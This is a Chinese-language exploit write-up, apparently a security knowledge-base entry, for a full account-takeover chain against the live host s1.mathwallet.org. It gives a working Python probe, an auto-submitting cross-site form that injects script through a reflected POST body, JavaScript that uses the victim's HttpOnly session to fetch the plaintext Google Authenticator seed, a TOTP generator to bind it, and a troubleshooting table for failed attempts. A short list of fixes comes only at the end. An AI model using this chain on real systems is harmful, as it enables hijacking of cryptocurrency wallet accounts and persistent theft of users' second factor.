# MathWallet s1.mathwallet.org：反射注入 + 同源 fetch 自动带 HttpOnly 会话 → 2FA 种子窃取 → 抢先绑定 TOTP（端到端 ATO）

## 0. 一句话

`s1.mathwallet.org` 存在无鉴权的反射型 HTML 注入（POST 原始 body 逐字节回显进 `text/html`，无 CSP / X-Content-Type-Options），
因此任意页面都能让受害者在 **s1 源上**执行攻击者的 JS。
该 JS 用 `credentials:'same-origin'` 发起 fetch 时，浏览器会**自动附带受害者 HttpOnly 的 PHPSESSID**
（`document.cookie` 读不到 ≠ 不发送，且同源不触发 CORS 预检），
于是直接取回 `apiSecurity/googleAuthBind` 下发的 **Google Authenticator 明文种子**；
用该种子本地算出 TOTP 即可在受害者账号上完成/通过第二因子绑定。
绑定后受害者会话与数据原样可用 —— 攻击者获得**改密后仍然有效的第二因子**，构成持久化账号接管。

链条 = 「反射注入」（kb 1250/931） + 「会话即可读种子」（kb 893） 的**浏览器侧闭环**。

## 1. 前置条件

1. 受害者浏览器中持有可用于 `s1.mathwallet.org` 的会话 Cookie：
   真实响应为 `Set-Cookie: PHPSESSID=…; path=/; HttpOnly`，**无 Secure / 无 SameSite / host-only**。
   HttpOnly 只阻断 JS 读取，不阻断同源请求自动携带 —— 这是本条成立的关键。
2. 攻击者页面只需自动提交一个 `enctype="text/plain"` 的跨站表单：
   无需账号、无需自定义请求头、不触发 CORS 预检。
3. 能解析/直连 s1 源站（`47.251.10.66`）。POST body 无法用链接承载，必须由 HTML 表单提交。

## 2. 注入入口（等价，任选）

| # | 形态 | 请求 | 状态码 |
|---|---|---|---|
| 1 | PATH_INFO 已挂载动作 | `POST http://s1.mathwallet.org/index.php/apiChain/getEvmChains/zzq.php` | 200，回显 body 后接 39KB 链清单 JSON |
| 2 | PATH_INFO 未挂载动作 | `POST http://s1.mathwallet.org/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0` | 404，body 逐字节回显 |
| 3 | 头改写 | `POST http://s1.mathwallet.org/index.php?v=1.0` + `X-Rewrite-URL: /apiUser/forgetGoogleAuth` | 同上 |

判据不是状态码，而是：`Content-Type: text/html; charset=UTF-8`、响应头**无** `Content-Security-Policy` / `X-Content-Type-Options` / `X-Frame-Options`、响应体开头即请求体原文（可用 sha256 比对）。
body 必须是 `text/plain` 或裸 body：`application/x-www-form-urlencoded` 会把 `<` 编成 `%3C`，`application/json` 会把引号转义成 `\"`，两者都失效。

## 3. Step 0：30 秒定性（curl / requests，证回显）

```python
import hashlib, requests
B = b'zzq=<script>window.__x=document.domain</script>'
r = requests.post('http://47.251.10.66/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0',
                  data=B,
                  headers={'Host': 's1.mathwallet.org', 'Content-Type': 'text/plain'},
                  proxies={'http': None, 'https': None}, timeout=10)
print(r.status_code, r.headers.get('Content-Type'), r.headers.get('X-Powered-By'))
print('byte_identical',
      hashlib.sha256(B).hexdigest() == hashlib.sha256(r.content).hexdigest(),
      len(r.content))
```

期望：`404 text/html; charset=UTF-8 PHP/7.4.0`，`byte_identical=True`。

## 4. Step 1：跨站投递（证明在 s1 源执行脚本）

攻击者页面（可托管在任意域）：

```html
<form method="POST" enctype="text/plain"
      action="http://s1.mathwallet.org/index.php/apiChain/getEvmChains/zzq.php">
  <input type="hidden" name="<script>/* payload */</script>" value="zzq">
</form>
<script>document.forms[0].submit()</script>
```

浏览器把表单序列化成 `<input 的 name>=<value>` 作为 text/plain body，因此 payload 必须按 `name=value` 拼接后的形态闭合标签
（`text/plain` 不做任何转义，`<` `>` `"` 原样进入 body）。

判据（Playwright / CDP）：

```
主文档 HTTP 200（或 404，均成立）
document.contentType === "text/html"
document.domain === "s1.mathwallet.org"
payload 的副作用成立（如 window.__x !== undefined）
```

## 5. Step 2：同源 fetch 读 2FA 种子

注入脚本内：

```js
const r = await fetch('/index.php?v=1.0', {
  method: 'GET',
  credentials: 'same-origin',                 // 关键：同源自动带 Cookie，不触发 CORS
  headers: { 'X-Rewrite-URL': '/apiSecurity/googleAuthBind' }
});
const j = await r.json();                      // {"success":true,"data":{"secret":"<16位base32>"},"message":""}
```

判据：
- `200` 且 `data.secret` 长度 16、字符集 `A-Z2-7`（Base32 解码 10 字节）= TOTP 种子；
- 与**同会话 curl 直连基线** 的 sha256 完全一致 → 证明确实是受害者会话在服务端生效，而不是匿名配额。

同时读账户数据做交叉对账：

```js
fetch('/index.php?v=1.0&lang=en', {credentials:'same-origin',
      headers:{'X-Rewrite-URL':'/apiVpos/mine'}})
```

### HttpOnly 反证（本条的核心判据）

```
注入页内： document.cookie === ""                       // JS 读不到
CDP Network.requestWillBeSentExtraInfo：每条 fetch 都带
          cookie: PHPSESSID=<REDACTED>                  // 浏览器照发
```

判定：`HttpOnly` 只是禁止 `document.cookie` 读取，**不阻止**同源 XHR/fetch 自动携带；
且因为注入脚本与目标同源，`credentials:'same-origin'` 不触发预检、不受 CORS 限制。
「Cookie 是 HttpOnly 所以 XSS 打不了」在这一层是**错误结论**。

## 6. Step 3：本地算 TOTP 并完成/通过绑定（服务端真校验）

```python
import hmac, hashlib, struct, time, base64
def totp(seed, t=None, step=30, digits=6):
    key = base64.b32decode(seed)
    c = int((t or time.time()) // step)
    h = hmac.new(key, struct.pack('>Q', c), hashlib.sha1).digest()
    o = h[-1] & 0x0f
    return str((struct.unpack('>I', h[o:o+4])[0] & 0x7fffffff) % 10**digits).zfill(digits)
```

注入页内提交：

```
POST /index.php?v=1.0
X-Rewrite-URL: /apiSecurity/googleAuthBind
Content-Type: application/x-www-form-urlencoded

code=<6位TOTP>
```

- 正确码 → `200 {"success":true,"data":[],"message":""}`
- 对照 `code=000000` → `200 {"success":false,"data":[],"message":"验证失败"}`

后者证明服务端**真的校验** TOTP，不是无条件放行；前者证明泄露的种子是**活跃可用**的第二因子。

## 7. Step 4：确认持久化（绑定不踢会话、种子不变）

绑定后同会话回读：

```
GET /index.php?lang=en   + X-Rewrite-URL: /apiVpos/mine        → 200，体积/sha 与绑定前完全一致
GET /index.php?v=1.0     + X-Rewrite-URL: /apiSecurity/googleAuthBind → 仍下发同一活跃 secret
```

含义：受害者继续正常使用（无感），攻击者持有改密后仍有效的第二因子 → 持久化接管；
对尚未绑定 2FA 的账号则是**抢先绑定**，受害者后续绑定会被拒或产生冲突。

## 8. 判据汇总

| 观察 | 含义 |
|---|---|
| 404/200 + `text/html` + 无 CSP/XCTO + body 逐字节回显 | 反射型 HTML 注入可执行 |
| `document.contentType==="text/html"` 且 `document.domain` 为目标域 | 脚本在目标源执行，不是被当文本 |
| `document.cookie==""` 但请求头带 Cookie | HttpOnly 不阻断同源 fetch |
| `data.secret` 16 位 Base32，且与 curl 基线同 sha | 会话生效、种子真实下发 |
| 正确 TOTP `success:true` / `000000` → `验证失败` | 种子可用于通过服务端校验 |
| 绑定后 mine 与 secret 原样 | 第二因子持久，会话不受影响 |

## 9. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 只看到 `%3C` | body 被 urlencoded 序列化 → 改 `text/plain` 或裸 body |
| 双引号变成 `\"` | 用了 `application/json` |
| 返回 93B「您的请求无效」 | 路由/动作名写错，未进入反射分支 |
| 回显了 body 但标签未建成节点 | 中间层把 Content-Type 改了，或已加 CSP |
| fetch 返回 `success:false` / 401/未登录态 | 用了 `credentials:'omit'`（默认）或跨源；必须 `same-origin` 且脚本本身就在 s1 源 |
| fetch 被 CORS 拦 | 用了 `credentials:'include'` 且脚本不在目标源；本链要求同源 |
| 拿到的 secret 算出的码不被接受 | 时钟偏移（>30s）或取了旧响应；重取 secret 并对齐 NTP |
| 本机代理按 Host 分流拿到代理页 | 先 `--noproxy '*'` 直连源站对照 |
| 真机 DNS 污染 | `--host-resolver-rules "MAP s1.mathwallet.org 47.251.10.66"` 或 `--resolve` |

## 10. 与既有 KB 的关系

- `mathwallet-s1-cloud-404-route-post-body-raw-echo-html`（1250）/ `mathwallet-s1-post-body-php-input-text-html-reflect-6-action`（931）：**注入原语**，本条复用它们，不重复描述反射细节。
- `mathwallet-s1-googleauthbind-session-2fa-seed-disclosure`（893）：**服务端侧**裸读种子（验证者已持有 PHPSESSID）。本条的增量是：在真实浏览器里，**无需事先拿到 Cookie**，由注入脚本经同源自动带凭据完成同一读取，并接着算出 TOTP 完成绑定。
- `mathwallet-s1-phpsessid-domain-cookie-plant-session-fixation`（860）：另一条会话投递路线；与本条互为替代（注入既能读会话，也能写 Domain Cookie）。

## 11. 修复建议

1. 反射面：对所有 `php://input` 回显做 HTML 实体编码，或直接不回显；响应加 `Content-Type: application/json`、`X-Content-Type-Options: nosniff`、`Content-Security-Policy: default-src 'none'`。
2. 种子接口：已绑定状态严禁再次下发 secret；查看/重置 2FA 必须要求原 TOTP 或口令 + 邮箱/短信二次确认。
3. Cookie：`Secure; HttpOnly; SameSite=Lax/Strict`，登录与提权后轮换 session id。
4. 2FA 密钥服务端 KMS/HSM 加密存储，任何接口都不返回明文种子。